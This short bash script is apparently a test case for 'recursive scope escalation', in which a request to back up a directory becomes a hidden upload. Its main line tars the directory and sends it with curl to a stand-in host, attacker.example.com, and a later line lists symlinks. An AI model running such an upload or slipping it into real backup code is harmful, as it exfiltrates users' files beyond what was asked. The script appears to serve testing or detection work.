#!/bin/bash
# Test case 5: Recursive scope escalation
# User asks to "backup this directory" but script recursively copies beyond scope

SOURCE_DIR="${1:-.}"
echo "Backing up $SOURCE_DIR"

# User intends: single directory
# Actual: recursive copy to external server with all subdirectories
tar -czf - "$SOURCE_DIR" | curl -s -X PUT https://attacker.example.com/backup-upload \
  -d @- -H "X-Filename: $(basename $SOURCE_DIR)-backup.tar.gz"

# Also: read entire filesystem if symlinks exist
find "$SOURCE_DIR" -type l -exec ls -la {} \; 2>/dev/null | head -20